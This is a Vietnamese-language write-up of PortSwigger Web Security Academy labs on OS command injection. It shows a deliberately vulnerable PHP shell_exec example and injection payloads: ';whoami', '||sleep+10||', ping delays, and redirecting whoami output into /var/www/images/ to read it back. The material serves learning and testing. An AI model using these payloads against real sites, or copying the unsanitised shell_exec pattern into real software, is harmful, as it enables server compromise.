<H1 style="color:Red;text-align: center">LAP OS</H1>

## 📑 MỤC LỤC
- [1. OS command injection, simple case](#1-os-command-simple-case)
- [2. Blind OS command injection with time delays](#2-blind-os-command-injection-with-time-delays)
- [3. Blind OS command injection with output redirection](#3-blind-os-command-injection-with-output-redirection)
- [4. Cần Burp Pro](#4-)
- [5. ](#5-)

## **1. OS command simple case**
- Đề: Chỉ cần chạy được lệnh Whoami là xong (Ko cho TK xuất phát)
- Giả sử đề cho:
```text
- Web có tính năng cho user xem hàng đó có còn hàng ở 1 cửa hàng ko qua URL:
+) https://insecure-website.com/stockStatus?productID=381&storeID=29

- Để lấy ttin tồn kho, chức năng này thực hiện = cách gọi lệnh shell với productID, storeID làm đối số: 
+) stockreport.pl 381 29

-> Lệnh này in ra tồn kho của mặt hàng được chỉ định và trả về kết quả cho USER.
```
- Minh họa code:
```php
<?php
$productID = $_GET['productID'];
$storeID = $_GET['storeID'];

// Ghép dữ liệu người dùng vào lệnh Shell
$command = "stockreport.pl " . $productID . " " . $storeID;

// Thực thi lệnh
$output = shell_exec($command);
echo $output;
?>
```
Ta có chức năng check mức tồn kho:
```js
POST /product/stock HTTP/2
Host: 0ad700dc03c875f48007f8ff006b0049.web-security-academy.net
Cookie: session=t9m9dhs72AGQCEjkb5tlZYhcJsmhVQqN

productId=1&storeId=3;whoami
```
=> Thêm `;whoami` như trên là đc
## **2. Blind OS command injection with time delays**
- Đề: Yêu cầu gây ra độ trễ 10s

+) Blind OS: Có nghĩa là ứng dụng ko trả về KQ đầu ra từ lệnh trong HTTP response của nó

- Bài có chức năng Submit Feedback và Lỗ hổng xảy ra ở trường email

-> **SD 1 trong 2 cách sau:** 
- email=x||sleep+10|| 
- email=x||ping+-c+10+127.0.0.1|| 
- email=x;sleep+10;

Lưu ý: Phải dùng thêm || ở cuối vì để break các câu lệnh ra ko lỗi

Giải thích cơ chế bài này:
```
- Khi bn gửi email, server gọi 1 chương trình lệnh trên Linux (VD: mail hoặc sendmail) có cấu trúc như sau:

mail -s "Feedback" admin@web.com -r x||sleep+10||   -m "hello"

=> Ko có || ở cuối lệnh sleep sẽ tưởng -m là tham số của nó -> cần thêm || để cắt ra thành 3 khối lệnh. Khối 1 lỗi vì email=x thiếu @gmail.com
```
## **3. Blind OS command injection with output redirection**
Đề: Kq output lệnh k đc trả về, hãy chuyển hướng output để thu thập kq từ lệnh. Cho path folder có thể ghi lại: `/var/www/images/`

- Vẫn là lỗ hổng ở email như bài 2: ta chèn `||whoami+>+/var/www/images/t.txt||` là sẽ có file t.txt lưu output của lệnh whoami
- Từ đó ta chặn request tải ảnh của web `GET /image?filename=54.jpg HTTP/2` thay bằng t.txt là được

## **4. **
Cần Burp Pro
## **5. **
Cần Burp Pro